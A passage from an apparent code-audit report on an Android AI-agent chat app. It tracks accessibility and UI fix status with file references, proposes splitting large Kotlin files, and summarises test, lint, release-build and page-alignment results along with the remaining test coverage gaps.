| **`A3`** | Unlabeled `BasicTextField` inputs in Chat Search & Floating Composer Dock | **`FIXED`** | `ChatsHubScreen.kt:889-903` and `ChatThreadScreen.kt:4003-4035` hide visual placeholders via `clearAndSetSemantics {}` and attach permanent `contentDescription` semantics to `BasicTextField`. |
| **`A4`** | Sub-48dp touch targets on Kanban move trigger, Home Widgets, GenUI links & secondary controls | **`PARTIALLY FIXED`** | **Fixed:** Kanban move icon (`KanbanBoardPane.kt:524-531`, `48dp`), all 4 Home Widget XML button heights (`48dp`), Cron/Trigger/Skill/MCP primary actions (`48dp`), GenUI links `minHeight = 48.dp`.<br>**Still open:** Home Widgets still have **zero `contentDescription`s** on `"● "` / badge rows (`HyloWidgets.kt:284, 410, 566`) and clip vertically in 2 widget provider XMLs (`MED-17`); `WorkspacePathBreadcrumbs` (`WorkspaceFilesGitPane.kt:614-640`) is `~24dp` tall; GenUI links lack `minWidth = 48.dp`. |
| **`A5`** | Dual clickable boolean settings, checkbox rows, missing `Role.Tab`/`selected`, duplicate bottom-bar label, missing `stateDescription` & math `mergeDescendants` | **`PARTIALLY FIXED`** | **Fixed:** `SettingFieldRow` (`ConfigAndEnvPane.kt:1725-1785` `Role.Switch`), `HyloFloatingBottomBar` (`ExpressivePrimitives.kt:978-984` `contentDescription = null`), all 8 expandable disclosures across DesignSystem/GenUI/Chat (`stateDescription = "Expanded"/"Collapsed"`), `AgentIdentityPickerSheet` (`selected = isSelected`).<br>**Still open:** `GroupRoomsStage.kt:1045-1079` nests an editable `@handle` `OutlinedTextField` inside a `toggleable(Role.Checkbox)` row; `HyloConnectedButtonGroup` (`HyloExpressiveContainers.kt:401`) sets `Role.Tab` on `ToggleButton` without `SemanticsProperties.Selected`; standalone `Switch`es in `CapabilitiesStudioPane` / `ModelRoutingStudioPane` lack item labels; `RenderGenUiMathBlock` (`GenUiInlineText.kt:473`) lacks `mergeDescendants` / `clearAndSetSemantics`. |
| **`A6`** | Inline status banners, turn errors & `ServerRequestDeck` lack `liveRegion` | **`FIXED`** *(1 minor Hub banner left)* | `StudioDeckShell.kt:1707-1709`, `ChatThreadScreen.kt:1009, 2879`, `ServerRequestDeck.kt:140, 151, 162`, and `ChatsAttentionStrip` (`ChatsHubScreen.kt:1066`) all expose `Polite`/`Assertive` live regions. *(Only `CHATS_STATUS_BANNER` at `ChatsHubScreen.kt:350` & `BotModeChatsContent.kt:252` still lacks `liveRegion`.)* |
| **`C1`** | Four competing sub-navigation patterns across Studio Deck hubs | **`PARTIALLY FIXED`** | Top-level 4-tab switchers in `Agents`, `Routines`, and `Host` are unified onto `HyloConnectedButtonGroup(accessibilityRole = Role.Tab)`, while secondary sub-modes still mix `FilterChip` (`Capabilities`, `Cron`) and custom `HostSubModePill`s (`Host`). |
| **`C2`** | 20+ row lists wrapped in `HyloGroupedRowContainer`, hardcoded radii, AMOLED border clip & dual Chats FABs | **`PARTIALLY FIXED`** | **Fixed:** `HyloSegmentedCardGroup` AMOLED border moved to outer 24dp `Surface`; single clean M3 FAB in Chats Hub; `directoryEntries`, `installedSkills`, and `learningGraph` migrated to flat rows with `0.5.dp` dividers.<br>**Still open:** `EnvSecretsSubPane` (`ConfigAndEnvPane.kt:2765`) and `skillHubSearchResults` (`CapabilitiesStudioPane.kt:370`) still wrap 20–50+ rows in `HyloGroupedRowContainer`; hardcoded `RoundedCornerShape` literals remain in Wave 4 panes. |
| **`C3`** | Active Chat Top Bar conflates Rename & Model Picker; avatar inconsistency; Group Rooms bubble soup | **`PARTIALLY FIXED`** | **Fixed in Group Rooms:** `GroupRoomsStage.kt:616-651, 737-804` now uses unbordered `BasicTextField` and unboxed editorial prose by default.<br>**Still open in `ActiveChatTopBar` (`ChatThreadScreen.kt:1601-1848`):** `CHAT_TITLE_BUTTON` (`onOpenRename`) is an ~18dp-tall `12.sp` `Text` nested inside the `56.dp` `CHAT_MODEL_PICKER_BUTTON` (omitted entirely on canonical teammate threads, with no `"Rename session"` in `SessionModelPickerSheet` or overflow menu), and 4 different avatar color strategies coexist across `StudioDeckShell`, `AgentSwitcherSheet`, `ActiveChatTopBar`, and `ChatsHubScreen`. |
| **`C4`** | `GenUiFullScreenExpandDialog` & `GenUiImageLightboxDialog` ignore system bar insets | **`FIXED`** | Both `GenUiCoreAndBoardHost.kt:1164-1168` and `GenUiInteractiveAndPlanBlocks.kt:1767-1774` apply `.statusBarsPadding().navigationBarsPadding()`. |
| **`E1`** | Rotation / configuration-change data loss (`remember` vs `rememberSaveable`) | **`PARTIALLY FIXED`** | **Fixed:** `ServerRequestDeck` (`ApprovalCard`, `ClarifyCard`), `ApprovalRulesSheet`, `EventTriggersSheet`, `TeachRoutineSheets`, and `RenameAgentDialog`.<br>**Still open:** Parent open-sheet states (`showCreateTaskSheet`, `editingJob`, `editingTrigger`, `editingDotKey`, `showAddServerDialog`) in `KanbanBoardPane`, `CronRoutinesPane`, `ConfigAndEnvPane`, and `CapabilitiesStudioPane` use plain `remember` (unmounting child `rememberSaveable` fields on rotation!), and `CreateAgentDialog`, `GroupRoomsStage`, `ModelRoutingStudioPane`, and `WorkspaceFilesGitPane` use `remember`. |
| **`E2`** | Unconfirmed destructive actions (`Reset Memory`, `Archive` swipe, `Remove fallback`) | **`FIXED`** | All 3 original items are fixed: `"Reset memory store?"` `AlertDialog` (`RuntimeAndMemoryPane.kt:858-894`), `"Remove fallback provider?"` `AlertDialog` (`ModelRoutingStudioPane.kt:595-672`), and `"Archived · Undo"` snackbar + `"Archived"` filter chip (`ChatsHubScreen.kt:506-522, 973-976`). *(New audit identified single-tap `Deny` guardrail rule delete and `"Create PR"` in `MED-16`.)* |
| **`E3`** | Multi-pane / large-screen ergonomics stretch edge-to-edge outside `Chats` | **`PARTIALLY FIXED`** | `StudioDeckShell.kt:912-998` now centers `Agents`, `Routines` (non-Kanban), and `Host` inside `Modifier.widthIn(max = 800.dp)` (eliminating stretched full-tablet rows), though `>= 840.dp` tablets still use single-column lists + bottom sheets rather than 2-pane list-detail splits. |
| **`E4`** | Nested vertical scroll traps, IME collisions in sheets & Kanban horizontal paging | **`PARTIALLY FIXED`** | **Fixed in Kanban:** `KanbanBoardPane.kt:234-292` adds `rememberSnapFlingBehavior`, column jump chips, and auto-scroll.<br>**Still open in Bottom Sheets:** `SessionModelPickerSheet` (`ChatThreadScreen.kt:5252-5790`) places ~378dp of non-scrolling header cards above `LazyColumn(heightIn(max = 420.dp))`, collapsing model rows to `0–54dp` when the IME opens; `EditSchemaSettingSheet` (`ConfigAndEnvPane.kt:1904, 2012`) nests two `verticalScroll` columns. |

---

## 5. Architecture & Large-File Decomposition Roadmap

Thirteen production files exceed 2,000 LOC (topped by `ChatThreadScreen.kt` at 6,533 LOC and `ChatThreadViewModel.kt` at 5,097 LOC). Splitting these along natural state and UI boundaries will simultaneously eliminate recomposition hotspots (`MED-11`) and allow shared session/coordinate epoch cancellation (`APP-02`):

1. **`ChatThreadScreen.kt` (6,533 LOC) -> 7 cohesive UI files (`ui/chat/thread/`):**
   - `ChatThreadScreen.kt` (~750 LOC: scaffold, `LazyColumn` with `contentType` + `key`, jump-to-bottom FAB, sheet dispatch)
   - `ActiveChatTopBar.kt` (~600 LOC: narrow immutable `ChatHeaderUiModel`, `RoutineDeliveriesHeaderStrip`)
   - `ChatTimelineItems.kt` (~1,250 LOC: `UserPromptCapsule`, `StructuredPromptContent`, `PendingOutboxCapsule`, `CompactionDividerRow`)
   - `AssistantTurnRenderer.kt` (~1,200 LOC: `AssistantTurnBlock` without duplicate `SelectionContainer`, `UnifiedTurnProcessRail`, `FoldedTurnActivityRow`, `AgentPingToolPill`)
   - `FloatingComposerDock.kt` (~1,050 LOC: narrow `ComposerUiModel`, `AutoExpandingComposerLayout`, `QueuedAdmissionsStrip`, `SlashAutocompleteCard`)
   - `SessionModelPickerSheet.kt` (~850 LOC: refactored into a **single unified `LazyColumn`** so headers + search + model list scroll together cleanly under IME)
   - `ChatInspectionSheets.kt` (~800 LOC: `ContextBreakdownSheet`, `CheckpointsSheet`, `ChatDisplaySettingsSheet`)
2. **`ChatThreadViewModel.kt` (5,097 LOC) -> 5 testable components:**
   - `ChatTurnEventReducer.kt` (~1,450 LOC pure stateless reducer for WS events & transcript merging)
   - `ChatOutboxCoordinator.kt` (~650 LOC Room outbox queue, single-flight dispatch & retry)
   - `ChatAttachmentDraftManager.kt` (~550 LOC per-session draft/attachment cache & deterministic temp-file cleanup)
   - `SessionMutationController.kt` (~850 LOC generation-fenced mutations, branching, compaction, checkpoints, auto-title)
   - `ChatThreadViewModel.kt` (~1,200 LOC orchestrator owning `sessionScope` cancelled on every session/host/profile change)
3. **`AgentsStudioViewModel.kt` (3,854 LOC) -> `StudioCoordinateScope` + 4 domain controllers:**
   - Extract `StudioCoordinateScope` (~80 LOC epoch-fenced coroutine launcher) shared across `ProfilesAndGuardrailsController`, `GroupRoomsController`, `ModelRoutingController`, and `CapabilitiesHubController`.
4. **`ConfigAndEnvPane.kt` (3,028 LOC) -> 6 sub-screens matching `ChatSettingsSubScreen.kt`:**
   - Split out `AppSettingsSection.kt`, `Android16SystemSubScreen.kt`, `SchemaSettingSheets.kt`, `RawYamlConfigSubPane.kt`, and `EnvSecretsSubPane.kt`.

---

## 6. Live Verification, Lint, R8 & Test Coverage Results

### Live Execution Summary (`JDK 21.0.12`, Android SDK 36)

| Verification Gate | Result | Key Metrics & Observations |
| :--- | :---: | :--- |
| **Unit Tests (`7` modules, `68` suites)** | **403 / 403 Pass** *(1 transient flake on parallel run)* | `:core:protocol` (41), `:core:security` (15), `:core:database` (14), `:core:designsystem` (27), `:core:network` (61), `:core:genui` (31), `:app` (214). Under heavy CPU load, `Wave4HostControlPlaneTest.workspaceFilesEditUploadAndGitStageCommitFlow:212` timed out once on its 5s `Thread.sleep(25)` wall-clock loop and passed in 10s on standalone rerun (`LOW-10`). |
| **Android Lint (`:app:lintDebug`)** | **0 Errors**, 67 Warnings, 1 Hint | Actionable code warnings: `FrequentlyChangingValue` (`KanbanBoardPane.kt:257`), `VisibleForTests` (`StudioDeckViewModel.kt:63`), `ConfigurationScreenWidthHeight` (`AgentsStudioScreen.kt:744`), `ModifierParameter` (`AgentsStudioScreen.kt:306`, `GroupRoomsStage.kt:335`), `SmallSp` (`10sp` in `widget_hylo_living_brief.xml`), `NestedWeights` / `HardcodedText` (`widget_hylo_teammates.xml`). |
| **Release R8 Build (`:app:assembleRelease`)** | **`BUILD SUCCESSFUL`** | Signed APK (`17.55 MB` compressed / `19.96 MB` raw, single `8.0 MB` `classes.dex`), `apksigner verify -v` passed (`APK Signature Scheme v2: true`). R8 `seeds.txt` confirmed `HyloBackgroundSyncWorker(Context, WorkerParameters)` and all Services/Receivers survive shrinking, while highlighting `9,112` pinned seeds from over-broad `app/proguard-rules.pro` (`MED-18`). |
| **16 KB Native Page Alignment (`zipalign -c -P 16 -v 4`)** | **`Verification successful`** | All 12 uncompressed `.so` binaries (`libandroidx.graphics.path.so`, `libdatastore_shared_counter.so`, `libsqliteJni.so` across `arm64-v8a`, `armeabi-v7a`, `x86`, `x86_64`) have `0x4000` (16 KB) ELF `PT_LOAD` alignment and 16 KB ZIP data-offset alignment for Android 15/16 Google Play compliance. |

### Highest-Leverage Test Coverage Gaps to Close Next

1. **API-Level Boundary Tests (`SDK 29..33` and `SDK 36`):** 67 of 68 test suites run at Robolectric `sdk = 34` (1 at `sdk = 35`), leaving `@RequiresApi(36)` Android 16 `Notification.ProgressStyle` Live Updates and pre-API-34 fallback branches (`minSdk = 29`..`33` in `TileService`, `KeepAliveService`, `SystemIntents`) at 0% automated execution.
2. **Security & SSRF Regression Tests:** Add unit tests for `CleartextEndpointOkHttp` (DNS rebinding & pooled socket peer changes), `isPublicPreviewAddress` IPv6 NAT64/6to4/Teredo vectors (`SEC-04`), `AuthenticatedGatewayMediaLoader` cross-origin `/api/media` & `/api/media/proxy` validation (`SEC-02`), concurrent `CredentialVault` RMW (`MED-02`), and actual `ModalBottomSheet` child-window `FLAG_SECURE` assertions (`SEC-03`).
3. **Cold-Start & Cross-Coordinate Lifecycle Tests:** Add tests for cold-start inline `Approval` / `Clarify` notification actions (`SYS-02`), `HyloBackgroundSyncWorker` waking from `Disconnected` (`SYS-03`), Onboarding overlay Back dismissal while PKCE/cloud-wake is running (`APP-03`), delayed RPCs resolving after session/host/profile switch (`APP-02`), and `ChatSettingsSubScreen` / `NotificationSettingsSubScreen` UI flows.
4. **R8 & Instrumentation Smoke Suite:** Add a minimal `androidTest` (or JVM R8-minified JAR test) exercising `BundledSQLiteDriver` (`libsqliteJni.so`), `MigrationTestHelper` (`1 -> 2 -> 3 -> 4 -> 5`), and generic `kotlinx.serialization` round-trips on R8-minified bytecode.
